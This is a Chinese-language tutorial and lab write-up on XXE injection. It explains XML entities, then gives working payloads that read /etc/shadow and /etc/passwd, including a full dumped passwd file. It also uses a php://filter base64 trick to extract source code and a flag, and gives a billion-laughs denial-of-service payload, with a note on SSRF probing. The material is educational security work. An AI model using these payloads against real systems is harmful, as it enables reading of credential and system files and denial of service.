## 0x00 原理 ##

XXE（XML External Entity attack)，就是XML外部实体注入攻击，这个漏洞实在对非安全的外部实体数据进行处理时引发的安全问题。XML1.0标准里，XML文档结构里定义了实体这个概念，实体可以通过预定在文档中调用，实体的标识符可访问本地或远程内容，在这个过程中就可能导致信息泄漏等安全问题。



这里简要介绍一下xml：xml是指可扩展标记语言，设计的宗旨是传输数据，而非显示数据，它的标签没有被预定义，需要自行定义标签。xml被设计为具有自我描述性。

![](http://120.78.67.115/usr/photo/photos/1.png)

DTD(文档类型定义）

定义xml文档的合法构建模块。可以认为DTD定义了一种针对XML的格式描述，任何一个XML文件都可以引用。DTD可以在XML文档内申明也可以外部引用。

**实体又分为一般实体和参数实体1，一般实体的声明语法:<!ENTITY 实体名 "实体内容">引用实体的方式：&实体名；2，参数实体只能在DTD中使用，参数实体的声明格式： <!ENTITY % 实体名 "实体内容">引用实体的方式：%实体名；**

```
内部DTD文档
<!DOCTYPE 根元素  [定义内容]>

外部DTD文档：
<!DOCTYPE 根元素  SYSTEM “DTD文件路径”>

内外部DTD文档结合：
<!DOCTYPE 根元素  SYSTEM “DTD文件路径” [定义内容-]>
```





```
<?xml version="1.0" encoding="utf-8"?> //XML申明
<!DOCTYPE xxe [                 //文档格式
<!ELEMENT name ANY >         //定义标签名
<!ELEMENT name1 ANY >
<!ENTITY writer "Bill Gates">         //内部实体申明
<!ENTITY xxe SYSTEM "file:///etc/shadow" >]>  //外部实体

<!--文档元素-->
<root>
<name>&xxe;</name>
<name1>&writer;</name1>
</root>


```

在上面的代码中， XML外部实体 ‘xxe的值为：file:///etc/shadow。在解析XML文档的过程中，实体’xxe替换为URI(file:///etc/shadow)内容值。







## 0x01 实践 ##



随便传入一个东西，得到一个post包。

![](http://120.78.67.115/usr/photo/photos/2.png)



可以看到它支持XML格式可以进行XXE攻击。然后修改一下这个包

（这里发现一个问题，XML的申明和包之间的行间距为1，超过1则会报错）

```
<?xml version="1.0" encoding="utf-8"?> 
 
<!DOCTYPE xxe [
 
<!ELEMENT name ANY >
 
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
 
<root>
 
<name>&xxe;</name>
 
</root>
```

![](http://120.78.67.115/usr/photo/photos/3.png)

Response完整数据如下。

```
HTTP/1.1 200 OK
Host: www.saulty4ish.cn:9001
Connection: close
X-Powered-By: PHP/7.0.30
Content-type: text/html; charset=UTF-8

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
_apt:x:102:65534::/nonexistent:/usr/sbin/nologin
mysql:x:103:107:MySQL Server,,,:/nonexistent:/bin/false
epmd:x:104:108::/var/run/epmd:/usr/sbin/nologin
Debian-exim:x:105:109::/var/spool/exim4:/usr/sbin/nologin
uuidd:x:106:111::/run/uuidd:/usr/sbin/nologin
rwhod:x:107:65534::/var/spool/rwho:/usr/sbin/nologin
redsocks:x:108:112::/var/run/redsocks:/usr/sbin/nologin
usbmux:x:109:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
miredo:x:110:65534::/var/run/miredo:/usr/sbin/nologin
Debian-snmp:x:111:113::/var/lib/snmp:/bin/false
ntp:x:112:114::/nonexistent:/usr/sbin/nologin
stunnel4:x:113:116::/var/run/stunnel4:/usr/sbin/nologin
rtkit:x:114:117:RealtimeKit,,,:/proc:/usr/sbin/nologin
postgres:x:115:118:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash
dnsmasq:x:116:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
messagebus:x:117:119::/nonexistent:/usr/sbin/nologin
iodine:x:118:65534::/var/run/iodine:/usr/sbin/nologin
arpwatch:x:119:121:ARP Watcher,,,:/var/lib/arpwatch:/bin/sh
sslh:x:120:125::/nonexistent:/usr/sbin/nologin
gluster:x:121:127::/var/lib/glusterd:/usr/sbin/nologin
couchdb:x:122:128:CouchDB Administrator,,,:/var/lib/couchdb:/bin/bash
geoclue:x:123:131::/var/lib/geoclue:/usr/sbin/nologin
sshd:x:124:65534::/run/sshd:/usr/sbin/nologin
colord:x:125:132:colord colour management daemon,,,:/var/lib/colord:/usr/sbin/nologin
saned:x:126:134::/var/lib/saned:/usr/sbin/nologin
speech-dispatcher:x:127:29:Speech Dispatcher,,,:/var/run/speech-dispatcher:/bin/false
avahi:x:128:135:Avahi mDNS daemon,,,:/var/run/avahi-daemon:/usr/sbin/nologin
pulse:x:129:136:PulseAudio daemon,,,:/var/run/pulse:/usr/sbin/nologin
Debian-gdm:x:130:138:Gnome Display Manager:/var/lib/gdm3:/bin/false
king-phisher:x:131:139::/var/lib/king-phisher:/usr/sbin/nologin
dradis:x:132:140::/var/lib/dradis:/usr/sbin/nologin
beef-xss:x:133:141::/var/lib/beef-xss:/usr/sbin/nologin
xipu:x:1000:1000::/home/xipu:/bin/sh
test/test:x:1001:1001::/home/test/test:/bin/sh
ftp:x:134:142:ftp daemon,,,:/srv/ftp:/usr/sbin/nologin
gyc:x:1002:1002::/home/gyc:/bin/sh
test:x:1003:1003::/home/test:/bin/sh

```

这个时候我们可以通过base64绕过。

```
php://filter/read=convert.base64-encode/resource=index.php
```

![](http://120.78.67.115/usr/photo/photos/4.png)



将得到的base64解码可以得到

```
<?php
header("Location:simplexml_load_string.php")
#flag is in flag.php
?>
```

将后面的名称替换掉，再将得到的base64解密

![](http://120.78.67.115/usr/photo/photos/5.png)

```
<?php
$flag="you_win";
?>
```

得到flag。



## 0x02 攻击 ##

1. 通过构造恶意代码，可以让攻击者读取到网页任意文件。（如上

2. 执行拒绝服务攻击

   ```
   <?xml version="1.0"?>
   
   	 <!DOCTYPE lolz [
   
   	 <!ENTITY lol "lol">
   
   	 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
   
   	 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
   
   	 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
   
   	 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
   
   	 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
   
   	 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
   
   	 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
   
   	 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
   
   	 ]>
   
   	 <lolz>&lol9;</lolz>
   ```

   该攻击是针对XML文档解析器的DOS攻击。通过创建一项递归的 XML 定义，在内存中生成十亿个”Ha！”字符串，从而导致 DOS 攻击。在处理完所有实体扩展之后，这个小的（<1 KB）XML块实际上将包含10 9 = 10 亿“lol”，占用近3GB的内存。解析非常慢，造成了拒绝服务器攻击。针对此类攻击的防御措施包括在文档丢失可接受的情况下限制在单个解析器中分配的内存，或者象征性地处理实体并仅在其内容被使用时（并且在某种程度上）延伸它们。

   参考wikipedia[data](https://en.wikipedia.org/wiki/Billion_laughs_attack)

3. 内网探测

   借助各种协议如http,XXE可以协助扫描内网,可以访问到内网开放WEB服务的Server,并获取其他信息

   可以进行SSRF攻击。





